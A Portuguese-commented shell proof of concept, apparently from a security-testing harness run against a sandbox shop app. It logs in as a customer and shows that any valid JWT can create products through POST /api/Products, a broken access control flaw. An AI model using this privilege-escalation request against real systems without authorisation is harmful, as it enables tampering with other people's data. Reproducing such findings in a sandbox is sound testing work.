#!/bin/sh
# E004 — Broken Access Control (A01) em POST /api/Products (routes/products.ts:16).
# O gate security.isAuthorized() (server.ts:29) e expressJwt sem checagem de papel
# (lib/insecurity.ts:26): basta qualquer JWT valido. ACCESS.md exige admin
# (deny guest/authenticated/customer). Logamos como customer A (role=customer)
# e criamos um produto.
#
# exit 0 = vuln reproduzida (customer criou produto, HTTP 201)
# exit 3 = ataque chegou mas a defesa resistiu (401/403, sem produto)
# exit 2 = falha de preparacao
set -u

BASE="${SANDBOX_BASE_URL:?SANDBOX_BASE_URL ausente}"
LOGIN="${PERSONA_CUSTOMER_A_LOGIN:?PERSONA_CUSTOMER_A_LOGIN ausente}"
PASS="${PERSONA_CUSTOMER_A_PASSWORD:?PERSONA_CUSTOMER_A_PASSWORD ausente}"

# --- Preparacao: login do customer (nao-admin) ---
LOGIN_BODY="$(printf '{"email":"%s","password":"%s"}' "${LOGIN}" "${PASS}")"
LRESP="$(curl -s -m 60 \
  -H 'Content-Type: application/json' \
  --data-binary "${LOGIN_BODY}" \
  "${BASE}/rest/user/login")" || { echo "curl login falhou"; exit 2; }

TOKEN="$(printf '%s' "${LRESP}" | jq -r '.authentication.token // empty' 2>/dev/null)"
if [ -z "${TOKEN}" ]; then
  echo "falha ao obter token do customer A"
  echo "${LRESP}"
  exit 2
fi
echo "== Preparacao: logado como customer (role=customer) =="
echo "umail=$(printf '%s' "${LRESP}" | jq -r '.authentication.umail // empty')"
echo

# --- Ataque: customer cria produto ---
ATK='{"name":"E004 pwned by customer","description":"created by non-admin","price":0.01}'
echo "== Requisicao de ataque =="
echo "POST ${BASE}/api/Products"
echo "Authorization: Bearer <token customer>"
echo "body: ${ATK}"
echo

RESP="$(curl -s -m 60 -w '\n%{http_code}' \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer ${TOKEN}" \
  --data-binary "${ATK}" \
  "${BASE}/api/Products")" || { echo "curl ataque falhou"; exit 2; }

CODE="$(printf '%s' "${RESP}" | tail -n1)"
BODY="$(printf '%s' "${RESP}" | sed '$d')"

echo "== Resposta =="
echo "HTTP ${CODE}"
echo "${BODY}"
echo

NEWID="$(printf '%s' "${BODY}" | jq -r '.data.id // empty' 2>/dev/null)"

if [ "${CODE}" = "201" ] && [ -n "${NEWID}" ]; then
  echo "== VULNERAVEL =="
  echo "Customer (role=customer) criou produto id=${NEWID}. ACCESS.md exige admin."
  exit 0
fi

echo "== Defesa resistiu =="
exit 3
